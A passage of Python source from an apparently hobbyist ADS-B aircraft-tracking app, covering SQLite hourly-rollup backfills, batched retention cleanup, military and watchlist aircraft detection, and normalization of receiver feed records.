            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.warning(f"Could not mark fresh-install backfill complete: {e}")
        with _hourly_backfill_lock:
            _hourly_backfill_state.update({"phase": "complete", "rows_total": 0})
        return

    # Real backfill needed. Run it now; the web UI starts when it finishes.
    with _hourly_backfill_lock:
        _hourly_backfill_state.update({
            "started_at": int(time.time()),
            "rows_total": n_rows,
        })
    logger.info(
        f"Building sightings_hourly rollup from {n_rows:,} existing rows "
        f"(one-time; the web UI starts when it finishes)"
    )
    _run_hourly_backfill(db_path, n_rows)


def _run_hourly_backfill(db_path: str, n_rows: int) -> None:
    """Backfill sightings_hourly from existing all_sightings rows.
    Called synchronously from init_db, before the schema migrations.

    Uses a window-function approach: ROW_NUMBER over (icao, hour_bucket)
    ordered by seen_at DESC tags the "latest sighting in this hour" row,
    then we filter to rn=1 to extract the last_* values, joining back
    against an aggregate query for the count/min/max/first/last_seen_at.

    Single pass over all_sightings — much faster than correlated
    subqueries (which scale O(n²) per bucket). Tested: 20k rows in
    ~0.3s, scaling roughly linearly to ~2 minutes for 7.4M rows."""
    global _hourly_backfill_state
    conn = None
    try:
        conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
        t0 = time.time()

        # The aggregate part: counts, extremes, and timing per (icao, bucket).
        # The "latest row" part: pick the row with MAX(seen_at) per bucket
        # to provide the last_* snapshot fields. Joined inline.
        #
        # SQLite handles a CTE-with-window-function efficiently here because
        # all_sightings has idx_all_seen / idx_all_icao_seen that the planner
        # can use for the partition. The output is pre-grouped — no
        # post-INSERT dedup needed.
        # IMMEDIATE: take the write lock up front, so another writer waits
        # (busy timeout) instead of failing this transaction mid-way.
        conn.execute("BEGIN IMMEDIATE")
        conn.execute("""
            INSERT OR REPLACE INTO sightings_hourly (
                icao, hour_bucket, callsign, aircraft_type, type_desc,
                sighting_count, first_seen_at, last_seen_at,
                last_lat, last_lon, last_altitude, last_speed,
                min_altitude, max_altitude, max_speed, last_squawk
            )
            WITH ranked AS (
                SELECT
                    icao,
                    (seen_at / 3600) * 3600 AS hour_bucket,
                    callsign, aircraft_type, type_desc,
                    seen_at, lat, lon, altitude, speed, squawk,
                    ROW_NUMBER() OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                        ORDER BY seen_at DESC
                    ) AS rn,
                    COUNT(*) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_count,
                    MIN(seen_at) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_first,
                    MAX(seen_at) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_last,
                    MIN(altitude) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_min_alt,
                    MAX(altitude) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_max_alt,
                    MAX(speed) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_max_speed
                FROM all_sightings
            )
            SELECT
                icao, hour_bucket,
                COALESCE(callsign, '')      AS callsign,
                COALESCE(aircraft_type, '') AS aircraft_type,
                COALESCE(type_desc, '')     AS type_desc,
                bucket_count, bucket_first, bucket_last,
                lat, lon, altitude, speed,
                bucket_min_alt, bucket_max_alt, bucket_max_speed,
                COALESCE(squawk, '')        AS last_squawk
            FROM ranked
            WHERE rn = 1
        """)
        rows_inserted = conn.execute(
            "SELECT COUNT(*) FROM sightings_hourly"
        ).fetchone()[0]
        conn.execute(
            "INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
            ("hourly_rollup_backfilled", "1"),
        )
        conn.commit()
        conn.close()
        elapsed = time.time() - t0

        with _hourly_backfill_lock:
            _hourly_backfill_state.update({
                "phase": "complete",
                "finished_at": int(time.time()),
                "rows_processed": rows_inserted,
            })
        logger.info(
            f"Hourly-rollup backfill complete: {rows_inserted:,} rollup rows "
            f"from {n_rows:,} source sightings in {elapsed:.1f}s"
        )
    except Exception as e:
        if conn is not None:
            try:
                conn.close()  # rolls back; left open it holds the write lock until GC
            except sqlite3.Error:
                pass
        logger.error(f"Hourly-rollup backfill failed: {e}")
        with _hourly_backfill_lock:
            _hourly_backfill_state.update({
                "phase": "error",
                "finished_at": int(time.time()),
                "error": str(e),
            })


# --- v3.4.6: military_hourly + watchlist_hourly backfill machinery ---
# Same pattern as the v2.50.0 hourly_backfill above, applied to the
# two new rollup tables. Each backfill runs synchronously from init_db
# (one after another), tracks its own state, and marks completion in
# _aerodrome_meta with its own key.

_military_backfill_state = {
    "phase": "unknown",
    "started_at": None,
    "finished_at": None,
    "rows_processed": 0,
    "rows_total": None,
    "error": None,
}
_military_backfill_lock = threading.Lock()

_watchlist_backfill_state = {
    "phase": "unknown",
    "started_at": None,
    "finished_at": None,
    "rows_processed": 0,
    "rows_total": None,
    "error": None,
}
_watchlist_backfill_lock = threading.Lock()


def get_military_backfill_status() -> Dict[str, Any]:
    """Snapshot of the military_hourly backfill state."""
    with _military_backfill_lock:
        return dict(_military_backfill_state)


def get_watchlist_backfill_status() -> Dict[str, Any]:
    """Snapshot of the watchlist_hourly backfill state."""
    with _watchlist_backfill_lock:
        return dict(_watchlist_backfill_state)


def _backfill_military_if_needed(db_path: str) -> None:
    """Build the military_hourly rollup from existing rows if this database
    predates it. Runs synchronously (see init_db). Idempotent — checks
    _aerodrome_meta."""
    global _military_backfill_state

    try:
        conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS _aerodrome_meta (
                key TEXT PRIMARY KEY, value TEXT NOT NULL
            )
        """)
        row = conn.execute(
            "SELECT value FROM _aerodrome_meta WHERE key = 'military_hourly_backfilled'"
        ).fetchone()
        if row and row[0] == "1":
            with _military_backfill_lock:
                _military_backfill_state.update({"phase": "complete"})
            conn.close()
            return

        # A failed COUNT is an error, never "no rows": marking the rollup
        # built without building it would let the migrations stamp
        # lifetime counts computed from an empty rollup. The outer except
        # records the error and leaves the flag unset (the next start retries).
        try:
            n_rows = conn.execute("SELECT COUNT(*) FROM military_sightings").fetchone()[0]
        finally:
            conn.close()
    except Exception as e:
        logger.warning(f"Could not check military_hourly_backfilled state: {e}")
        with _military_backfill_lock:
            _military_backfill_state.update({"phase": "error", "error": str(e)})
        return

    # Fresh install — no rows to backfill, just mark done so the
    # online write path is the sole writer going forward.
    if n_rows == 0:
        try:
            conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
            conn.execute(
                "INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
                ("military_hourly_backfilled", "1"),
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.warning(f"Could not mark fresh-install military backfill complete: {e}")
        with _military_backfill_lock:
            _military_backfill_state.update({"phase": "complete", "rows_total": 0})
        return

    with _military_backfill_lock:
        _military_backfill_state.update({
            "started_at": int(time.time()),
            "rows_total": n_rows,
        })
    logger.info(
        f"Building military_hourly rollup from {n_rows:,} existing rows "
        f"(one-time; the web UI starts when it finishes)"
    )
    _run_military_backfill(db_path, n_rows)


def _backfill_watchlist_if_needed(db_path: str) -> None:
    """Build the watchlist_hourly rollup from existing rows if this database
    predates it. Same shape as the military version above."""
    global _watchlist_backfill_state

    try:
        conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS _aerodrome_meta (
                key TEXT PRIMARY KEY, value TEXT NOT NULL
            )
        """)
        row = conn.execute(
            "SELECT value FROM _aerodrome_meta WHERE key = 'watchlist_hourly_backfilled'"
        ).fetchone()
        if row and row[0] == "1":
            with _watchlist_backfill_lock:
                _watchlist_backfill_state.update({"phase": "complete"})
            conn.close()
            return

        # A failed COUNT is an error, never "no rows": marking the rollup
        # built without building it would let the migrations stamp
        # lifetime counts computed from an empty rollup. The outer except
        # records the error and leaves the flag unset (the next start retries).
        try:
            n_rows = conn.execute("SELECT COUNT(*) FROM watchlist_sightings").fetchone()[0]
        finally:
            conn.close()
    except Exception as e:
        logger.warning(f"Could not check watchlist_hourly_backfilled state: {e}")
        with _watchlist_backfill_lock:
            _watchlist_backfill_state.update({"phase": "error", "error": str(e)})
        return

    if n_rows == 0:
        try:
            conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
            conn.execute(
                "INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
                ("watchlist_hourly_backfilled", "1"),
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.warning(f"Could not mark fresh-install watchlist backfill complete: {e}")
        with _watchlist_backfill_lock:
            _watchlist_backfill_state.update({"phase": "complete", "rows_total": 0})
        return

    with _watchlist_backfill_lock:
        _watchlist_backfill_state.update({
            "started_at": int(time.time()),
            "rows_total": n_rows,
        })
    logger.info(
        f"Building watchlist_hourly rollup from {n_rows:,} existing rows "
        f"(one-time; the web UI starts when it finishes)"
    )
    _run_watchlist_backfill(db_path, n_rows)


def _run_military_backfill(db_path: str, n_rows: int) -> None:
    """Backfill military_hourly from existing military_sightings rows.
    Called synchronously from init_db. Single-pass aggregate query, same
    window-function shape as _run_hourly_backfill but with the
    military-specific columns (no last_lat/lon/altitude/speed/min/max,
    PLUS special_label preserved from the most-recent row in each bucket
    via the rn=1 window). Idempotent via _aerodrome_meta marker."""
    global _military_backfill_state
    conn = None
    try:
        conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
        t0 = time.time()
        conn.execute("BEGIN IMMEDIATE")
        conn.execute("""
            INSERT OR REPLACE INTO military_hourly (
                icao, hour_bucket, callsign, aircraft_type, type_desc,
                special_label, sighting_count, first_seen_at, last_seen_at
            )
            WITH ranked AS (
                SELECT
                    icao,
                    (seen_at / 3600) * 3600 AS hour_bucket,
                    callsign, aircraft_type, type_desc, special_label,
                    seen_at,
                    ROW_NUMBER() OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                        ORDER BY seen_at DESC
                    ) AS rn,
                    COUNT(*) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_count,
                    MIN(seen_at) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_first,
                    MAX(seen_at) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600
                    ) AS bucket_last
                FROM military_sightings
            )
            SELECT
                icao, hour_bucket,
                COALESCE(callsign, '')      AS callsign,
                COALESCE(aircraft_type, '') AS aircraft_type,
                COALESCE(type_desc, '')     AS type_desc,
                COALESCE(special_label, '') AS special_label,
                bucket_count, bucket_first, bucket_last
            FROM ranked
            WHERE rn = 1
        """)
        rows_inserted = conn.execute(
            "SELECT COUNT(*) FROM military_hourly"
        ).fetchone()[0]
        conn.execute(
            "INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
            ("military_hourly_backfilled", "1"),
        )
        conn.commit()
        conn.close()
        elapsed = time.time() - t0
        with _military_backfill_lock:
            _military_backfill_state.update({
                "phase": "complete",
                "finished_at": int(time.time()),
                "rows_processed": rows_inserted,
            })
        logger.info(
            f"military_hourly backfill complete: {rows_inserted:,} rollup rows "
            f"from {n_rows:,} source sightings in {elapsed:.1f}s"
        )
    except Exception as e:
        if conn is not None:
            try:
                conn.close()  # rolls back; left open it holds the write lock until GC
            except sqlite3.Error:
                pass
        logger.error(f"military_hourly backfill failed: {e}")
        with _military_backfill_lock:
            _military_backfill_state.update({
                "phase": "error",
                "finished_at": int(time.time()),
                "error": str(e),
            })


def _run_watchlist_backfill(db_path: str, n_rows: int) -> None:
    """Backfill watchlist_hourly from existing watchlist_sightings rows.
    PK is THREE-way (icao, hour_bucket, watchlist_label), so the
    PARTITION BY in the window function is three columns, not two.
    Otherwise same shape as the military backfill. Idempotent."""
    global _watchlist_backfill_state
    conn = None
    try:
        conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
        t0 = time.time()
        conn.execute("BEGIN IMMEDIATE")
        conn.execute("""
            INSERT OR REPLACE INTO watchlist_hourly (
                icao, hour_bucket, watchlist_label, callsign,
                aircraft_type, type_desc, sighting_count,
                first_seen_at, last_seen_at
            )
            WITH ranked AS (
                SELECT
                    icao,
                    (seen_at / 3600) * 3600 AS hour_bucket,
                    watchlist_label,
                    callsign, aircraft_type, type_desc,
                    seen_at,
                    ROW_NUMBER() OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600, watchlist_label
                        ORDER BY seen_at DESC
                    ) AS rn,
                    COUNT(*) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600, watchlist_label
                    ) AS bucket_count,
                    MIN(seen_at) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600, watchlist_label
                    ) AS bucket_first,
                    MAX(seen_at) OVER (
                        PARTITION BY icao, (seen_at / 3600) * 3600, watchlist_label
                    ) AS bucket_last
                FROM watchlist_sightings
                WHERE watchlist_label IS NOT NULL AND watchlist_label != ''
            )
            SELECT
                icao, hour_bucket, watchlist_label,
                COALESCE(callsign, '')      AS callsign,
                COALESCE(aircraft_type, '') AS aircraft_type,
                COALESCE(type_desc, '')     AS type_desc,
                bucket_count, bucket_first, bucket_last
            FROM ranked
            WHERE rn = 1
        """)
        rows_inserted = conn.execute(
            "SELECT COUNT(*) FROM watchlist_hourly"
        ).fetchone()[0]
        conn.execute(
            "INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
            ("watchlist_hourly_backfilled", "1"),
        )
        conn.commit()
        conn.close()
        elapsed = time.time() - t0
        with _watchlist_backfill_lock:
            _watchlist_backfill_state.update({
                "phase": "complete",
                "finished_at": int(time.time()),
                "rows_processed": rows_inserted,
            })
        logger.info(
            f"watchlist_hourly backfill complete: {rows_inserted:,} rollup rows "
            f"from {n_rows:,} source sightings in {elapsed:.1f}s"
        )
    except Exception as e:
        if conn is not None:
            try:
                conn.close()  # rolls back; left open it holds the write lock until GC
            except sqlite3.Error:
                pass
        logger.error(f"watchlist_hourly backfill failed: {e}")
        with _watchlist_backfill_lock:
            _watchlist_backfill_state.update({
                "phase": "error",
                "finished_at": int(time.time()),
                "error": str(e),
            })


# Retention. Usually almost nothing is due, so this runs every 10 minutes. After a
# retention setting is lowered millions of rows can be due at once: one DELETE of
# 9.7M rows wrote a 1.5 GB WAL and shut every other writer out for as long as it
# ran. So: short transactions, a time budget, and the rest on the next round.
CLEANUP_INTERVAL_SEC = 600
CLEANUP_CATCH_UP_SEC = 10     # between rounds while rows are still due
CLEANUP_BUDGET_SEC = 2.0
CLEANUP_BATCH_ROWS = 5000
_next_cleanup_at = 0.0
_last_cleanup_retention = None


def _prune(conn: sqlite3.Connection, table: str, column: str, cutoff: int, deadline: float) -> Tuple[int, bool]:
    """Delete rows with `column` below cutoff, one committed batch at a time, until
    none are left or the deadline passes. `column` must be indexed. Returns
    (rows removed, finished). A table an old database doesn't have is finished."""
    removed = 0
    while True:
        try:
            n = conn.execute(
                f"DELETE FROM {table} WHERE rowid IN "
                f"(SELECT rowid FROM {table} WHERE {column} < ? LIMIT {CLEANUP_BATCH_ROWS})",
                (cutoff,)).rowcount
        except sqlite3.OperationalError as e:
            if "no such table" in str(e):
                return removed, True
            raise
        conn.commit()
        removed += n
        if n < CLEANUP_BATCH_ROWS:
            return removed, True
        if time.monotonic() >= deadline:
            return removed, False


def cleanup_old_data(db_path: str, retention: dict) -> bool:
    """Remove data older than each tab's retention window, for up to
    CLEANUP_BUDGET_SEC. Returns True when nothing is left to remove."""
    now = int(time.time())
    mil_cutoff = now - (retention["military_days"] * 86400)
    watch_cutoff = now - (retention["watchlist_days"] * 86400)
    all_cutoff = now - (retention["all_days"] * 86400)
    events_cutoff = now - (HEXDB_EVENTS_RETENTION_DAYS * 86400)
    # v3.4.184: takeoffs and landings keep their own, longer window (default a year).
    airport_cutoff = now - (int(retention.get("airport_days") or 365) * 86400)
    # Small tables first, so a long catch-up on all_sightings can't starve them.
    # The rollups go by their indexed bucket, once the whole bucket is past the
    # cutoff. aircraft_track_daily was never pruned: only today's rows are read, for
    # the Stats longest-track card, and each aircraft's best is kept on seen_aircraft.
    jobs = (
        ("hexdb_events", "ts", events_cutoff),
        ("airport_events", "at", airport_cutoff),
        ("concurrent_minute", "minute_bucket", all_cutoff),
        ("military_hourly", "hour_bucket", mil_cutoff - 3599),
        ("watchlist_hourly", "hour_bucket", watch_cutoff - 3599),
        ("aircraft_track_daily", "day_bucket", all_cutoff - 86399),
        ("military_sightings", "seen_at", mil_cutoff),
        ("watchlist_sightings", "seen_at", watch_cutoff),
        ("all_sightings", "seen_at", all_cutoff),
    )
    deadline = time.monotonic() + CLEANUP_BUDGET_SEC
    removed = {}
    finished = True
    conn = _open_db_conn(db_path)
    try:
        for table, column, cutoff in jobs:
            removed[table], finished = _prune(conn, table, column, cutoff, deadline)
            if not finished:
                break
    finally:
        conn.close()
    if any(removed.values()):
        n = removed.get
        logger.info(
            f"Cleanup: removed {n('military_sightings', 0)} military "
            f"({n('military_hourly', 0)} rollup), {n('watchlist_sightings', 0)} watchlist "
            f"({n('watchlist_hourly', 0)} rollup), {n('all_sightings', 0)} all, "
            f"{n('hexdb_events', 0)} hexdb-events, {n('airport_events', 0)} takeoff/landing, "
            f"{n('concurrent_minute', 0)} concurrent-minute, "
            f"{n('aircraft_track_daily', 0)} track-day old entries"
            + ("" if finished else "; more next round")
        )
    return finished


def run_due_cleanup(db_path: str, retention: dict) -> None:
    """Run cleanup when it's due, or at once when a retention setting has changed.
    If it raises it stays due, so the next poll tries again."""
    global _next_cleanup_at, _last_cleanup_retention
    if time.monotonic() < _next_cleanup_at and retention == _last_cleanup_retention:
        return
    with _maintenance("cleanup"):
        finished = cleanup_old_data(db_path, retention)
    _last_cleanup_retention = dict(retention)
    _next_cleanup_at = time.monotonic() + (CLEANUP_INTERVAL_SEC if finished else CLEANUP_CATCH_UP_SEC)


# =============================================================================
# Military Detection
# =============================================================================

def is_military(aircraft: Dict, config: Dict) -> Tuple[bool, str]:
    """Returns (is_military, special_label)."""
    mil_config = config.get("military", {})
    icao = aircraft.get("hex", "").strip().upper()
    callsign = aircraft.get("flight", "").strip().upper()
    db_flags = aircraft.get("dbFlags", 0)

    # Special aircraft (AF1, AF2, etc.)
    specials = mil_config.get("special_aircraft", {})
    for special_icao, info in specials.items():
        if icao == special_icao.upper():
            return True, info.get("label", "")

    # dbFlags bit 0
    if mil_config.get("use_db_flags", True) and isinstance(db_flags, int) and (db_flags & 1):
        return True, ""

    # Explicit military flag
    if aircraft.get("military", False):
        return True, ""

    # Callsign prefixes
    for prefix in mil_config.get("callsign_prefixes", []):
        if callsign and callsign.startswith(prefix.upper()):
            return True, ""

    # ICAO hex prefixes
    for prefix in mil_config.get("icao_prefixes", []):
        if icao and icao.startswith(prefix.upper()):
            return True, ""

    return False, ""


# =============================================================================
# Watchlist
# =============================================================================

def build_watchlist_lookup(config: Dict) -> Dict:
    """Build fast lookup from config. Never touches the network: tails come
    from the shared tail table, and run_collector rebuilds this when the hexdb
    worker settles one (see watchlist_signature)."""
    lookup = {
        "icao_map": {},             # exact ICAO hex → label
        "callsign_prefixes": [],    # list of (prefix, label) tuples
        "model_substrings": [],     # list of (substring_lowercase, label) tuples
                                    # — matches against aircraft_type (e.g. S22T)
                                    # and type_desc (e.g. "CIRRUS SR-22 Turbo")
    }
    watchlist = config.get("watchlist", []) or []
    sync_watchlist_tails(config)
    tail_map = watchlist_tail_map()

    for entry in watchlist:
        label = entry.get("label", "Watched")

        if entry.get("icao"):
            icao = entry["icao"].strip().upper()
            lookup["icao_map"][icao] = label
            logger.info(f"Watchlist: ICAO {icao} → '{label}'")
        elif entry.get("tail"):
            for icao in tail_map.get(_tail_key(entry["tail"]), []):
                lookup["icao_map"][icao] = label
        elif entry.get("callsign"):
            prefix = entry["callsign"].strip().upper()
            lookup["callsign_prefixes"].append((prefix, label))
            logger.info(f"Watchlist: callsign prefix '{prefix}' → '{label}'")
        elif entry.get("model"):
            needle = entry["model"].strip().lower()
            if needle:
                lookup["model_substrings"].append((needle, label))
                logger.info(f"Watchlist: model substring '{needle}' → '{label}'")

    return lookup


def match_watchlist(aircraft: Dict, lookup: Dict) -> Optional[str]:
    """Returns watchlist label if matched, None otherwise."""
    icao = aircraft.get("hex", "").strip().upper()
    callsign = aircraft.get("flight", "").strip().upper()

    if icao in lookup["icao_map"]:
        return lookup["icao_map"][icao]

    for prefix, label in lookup["callsign_prefixes"]:
        if callsign and callsign.startswith(prefix):
            return label

    # Model match — case-insensitive substring against type code and description
    if lookup.get("model_substrings"):
        ac_type, ac_desc = (x.lower() for x in type_and_desc(aircraft))
        for needle, label in lookup["model_substrings"]:
            if needle in ac_type or needle in ac_desc:
                return label

    return None


# =============================================================================
# Normalize
# =============================================================================

def _to_number(v):
    """Coerce v to a finite float if possible, else None. Handles strings
    like 'ground' (which some ADS-B feeds send for altitude) by returning
    None. Non-finite values are None too: JSON's 1e999 parses as inf, and
    one inf altitude stored as a record used to break /api/stats."""
    if v is None:
        return None
    try:
        f = float(v)
    except (TypeError, ValueError):
        return None
    return f if math.isfinite(f) else None


# v3.4.141: string fields the poll reads from each feed record. A record
# carrying any other type in one of these (`flight: null`, a numeric `desc`)
# used to raise inside the per-aircraft loop and abort the whole poll — every
# poll, for as long as that aircraft stayed in range.
_FEED_STR_FIELDS = ("hex", "flight", "callsign", "t", "type", "desc",
                    "description", "r", "ownOp")


_skipped_record_logged_at = 0.0


def _log_skipped_record(raw: Dict, err: Exception) -> None:
    """Warn about a feed record the poll had to skip — at most every 10
    minutes, since the same aircraft repeats it on every poll."""
    global _skipped_record_logged_at
    if time.time() - _skipped_record_logged_at >= 600:
        _skipped_record_logged_at = time.time()
        logger.warning(f"Skipped a malformed aircraft record (hex "
                       f"{str(raw.get('hex'))[:12]!r}): {type(err).__name__}: {err}")


def _sanitize_feed_record(raw: Dict) -> Dict:
    """A copy of one feed record without wrongly-typed string fields or
    non-finite numbers, so every reader downstream sees well-formed data."""
    return {k: v for k, v in raw.items()
            if not (k in _FEED_STR_FIELDS and not isinstance(v, str))
            and not (isinstance(v, float) and not math.isfinite(v))}


# v3.4.138: aircraft type code. The feed's `t` is the ICAO type designator,
# but only readsb run with --db-file sends it (stock readsb installs don't;
# dump1090-fa/PiAware never does). Both use `type` for the MESSAGE SOURCE
# ("adsb_icao", "mlat", …), so the old `t or type` fallback stored
# "adsb_icao" as the aircraft type on those installs — no silhouettes, a
# junk Type column, junk top-types stats. Only designator-shaped values are
# accepted; when the feed has none, hexdb's ICAOTypeCode fills in.
_TYPE_DESIGNATOR_RE = re.compile(r"^[A-Z0-9]{2,4}$")


def feed_type_code(raw: Dict) -> str:
    """The feed's ICAO type designator, or '' when it carries none. `t` is
    trusted once upper-cased; `type` only when it is already an upper-case
    designator — readsb/dump1090 send their message-source values there in
    lower case, so those never pass."""
    t = raw.get("t")
    if isinstance(t, str) and _TYPE_DESIGNATOR_RE.match(t.strip().upper()):
        return t.strip().upper()
    ty = raw.get("type")
    if isinstance(ty, str) and _TYPE_DESIGNATOR_RE.match(ty.strip()):
        return ty.strip()
    return ""


# v3.4.179: readsb run with --db-file also sends each aircraft's registration
# (`r`) and its registered owner (`ownOp`, the legal owner of record: often a
# bank trustee on an airliner). Kept per aircraft so the owner line can show it
# beside hexdb's name, and for aircraft hexdb doesn't know.
_REGISTRATION_RE = re.compile(r"^[A-Z0-9][A-Z0-9-]{1,9}$")
_OWNER_MAX_LEN = 120


def feed_registration(raw: Dict) -> str:
    """The feed's registration (`r`), upper-cased, or '' when it carries none
    or the value isn't registration-shaped."""
    r = raw.get("r")
    r = r.strip().upper() if isinstance(r, str) else ""
    return r if _REGISTRATION_RE.match(r) else ""


def feed_owner(raw: Dict) -> str:
    """The feed's registered owner (`ownOp`) with control characters turned
    into spaces and whitespace collapsed, or '' when it carries none."""
    o = raw.get("ownOp")
    if not isinstance(o, str):
        return ""
    return " ".join("".join(ch if ch.isprintable() else " " for ch in o).split())[:_OWNER_MAX_LEN]


def _looked_up_type(raw: Dict, key: str) -> str:
    """Type designator for a feed record: the feed's own, else the hexdb
    type code already in memory. Never does I/O — _warm_type_codes and the
    resolver worker fill the cache off the hot path."""
    return feed_type_code(raw) or (_TYPE_CODE_CACHE.get(key, "") if key else "")


def type_and_desc(raw: Dict, icao: str = "") -> Tuple[str, str]:
    """(type designator, description) for a feed record. v3.4.211: for a US
    aircraft the FAA registry's when the lookup names another plane or none
    (faa_types.py)."""
    key = icao or clean_icao_hex(raw.get("hex"))
    return faa_types.correct(key, _looked_up_type(raw, key),
                             raw.get("desc") or raw.get("description") or "", raw.get("year"))


def _check_type_against_flight(conn, raw: Dict, ac: Dict) -> None:
    """v3.4.211: when the FAA's type and the receiver's differ, let how it flies
    say if the FAA's record is behind (faa_types.observe)."""
    if faa_types.observe(ac["hex"], _looked_up_type(raw, ac["hex"]), ac["speed"], ac["altitude"], _engine_class):
        faa_types.save_doubts(conn)
        ac["aircraft_type"], ac["type_desc"] = type_and_desc(raw, ac["hex"])


def _warm_type_codes(conn, raw_list: List) -> None:
    """For this poll's aircraft whose feed carries no type code: load the
    hexdb type codes already cached in hexdb_cache (one batched lookup, so a
    restart doesn't wait on the resolver), and queue the rest for the hexdb
    resolver so their codes land within seconds. Non-ICAO (~) hexes are
    skipped — hexdb can't know them."""
    want = []
    for raw in raw_list:
        if not isinstance(raw, dict) or feed_type_code(raw):
            continue
        hx = clean_icao_hex(raw.get("hex"))
        if hx and not hx.startswith("~") and hx not in _TYPE_CODE_CACHE:
            want.append(hx)
    if not want:
        return
    try:
        for i in range(0, len(want), 500):     # stay under SQLite's variable cap
            chunk = want[i:i + 500]
            rows = conn.execute(
                "SELECT icao, type_code FROM hexdb_cache "
                f"WHERE icao IN ({','.join('?' * len(chunk))}) "
                "AND type_code IS NOT NULL", chunk).fetchall()
            for icao, code in rows:
                _TYPE_CODE_CACHE[icao] = code
    except sqlite3.Error as e:
        logger.debug(f"type-code warm read failed: {e}")
    queued = False
    for hx in want:
        if hx not in _TYPE_CODE_CACHE:
            queued = hexdb_resolver.enqueue(hx) or queued
    if queued:
        hexdb_resolver.start_worker()


def normalize(raw: Dict) -> Dict:
    """Convert raw receiver data into clean format."""
    aircraft_type, type_desc = type_and_desc(raw)
    return {
        # v3.4.84: validated hex (only ~?[0-9A-F]{6}); '' if invalid, which the
        # caller's `if not ac["hex"]: continue` guard drops. See clean_icao_hex.
        "hex": clean_icao_hex(raw.get("hex")),
        "callsign": (raw.get("flight") or raw.get("callsign") or "").strip(),
        "speed": _to_number(raw.get("gs") or raw.get("speed")),
        "lat": _to_number(raw.get("lat")),
        "lon": _to_number(raw.get("lon")),
        "altitude": _to_number(raw.get("alt_baro") or raw.get("altitude") or raw.get("alt")),
        "aircraft_type": aircraft_type,
        "type_desc": type_desc,
        # Squawk is a 4-digit octal transponder code as a string, e.g. "1200".
        # Normalized to uppercase zero-padded 4 chars. Invalid/missing → "".
        "squawk": _normalize_squawk(raw.get("squawk")),
        # v3.4.179: from the receiver's aircraft database; '' when it has none.
        "registration": feed_registration(raw),
        "feed_owner": feed_owner(raw),
        # v3.4.206: the year it was built (the FAA registry's for a US plane,
        # else the feed's `year`); None when neither knows, and for a PIA.
        "year_built": aircraft_age.build_year(clean_icao_hex(raw.get("hex")), raw.get("year")),
    }


def _normalize_squawk(raw) -> str:
    """ADS-B feeds expose squawk as a 4-digit string or number. We want a
    clean 4-char string or empty string if the value is missing/malformed.
    Valid octal squawks only use digits 0-7, but we don't enforce that here
    — we accept anything 4 digits since some receivers occasionally send
    slightly off values and we'd rather preserve than drop."""
    if raw is None:
        return ""
    s = str(raw).strip()
    if not s:
        return ""
    # Strip leading zeros that some formatters add beyond 4 chars, then
    # zero-pad back up to 4. e.g. "7700" stays "7700", "200" → "0200".
    try:
        # v3.4.140: non-digits are malformed (as the docstring says) — they
        # used to pass through as s[:4] and reach the UI as raw HTML.
        return s.zfill(4)[-4:] if s.isdigit() else ""
    except Exception:
        return ""


# =============================================================================
# All-Time Records (Wave 3)
# =============================================================================


def _haversine(lat1, lon1, lat2, lon2, unit="mi"):
    """Great-circle distance between two points. Returns unit as specified.

    v2.79.0: thin wrapper around distance.haversine() — preserved as a
    private name in this module because line 2416 calls it directly.
    distance.haversine() is the canonical home; this delegate keeps the
    call site stable.
    """
    return _dist_haversine(lat1, lon1, lat2, lon2, unit=unit)


def _update_record(conn, record_type: str, new_value: float, beats: str,
                   ac: Dict, now: int, extra: str = "", confirm=None):
    """Update an all-time record if the new value beats the stored one.

    beats='gt' → update if new_value > stored value (records like fastest, furthest, highest)
    beats='lt' → update if new_value < stored value (records like lowest altitude)
    confirm    → optional check that has to pass too, asked only when the record
                 would change, so it costs nothing on an ordinary reading
    """
    # Coerce new_value to float. If it's not numeric (e.g. string "ground"
    # from some ADS-B feeds), skip this update rather than crashing.
    try:
        new_value = float(new_value)
    except (TypeError, ValueError):
        return False

    row = conn.execute(
        "SELECT value FROM stats_records WHERE record_type = ?",
        (record_type,)
    ).fetchone()
    if row is None:
        if confirm and not confirm():
            return False
        # First record — insert
        conn.execute("""
            INSERT INTO stats_records (record_type, value, icao, callsign,
                                        aircraft_type, set_at, extra)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        """, (record_type, new_value, ac.get("hex", ""), ac.get("callsign", ""),
              ac.get("aircraft_type", ""), now, extra))
        return True
    # Coerce stored value too — it came from SQLite as whatever type was
    # originally inserted, which might predate this fix.
    try:
        stored = float(row[0])
    except (TypeError, ValueError):
        if confirm and not confirm():
            return False
        # Corrupt stored value — overwrite it with our new good value
        conn.execute("""
            UPDATE stats_records
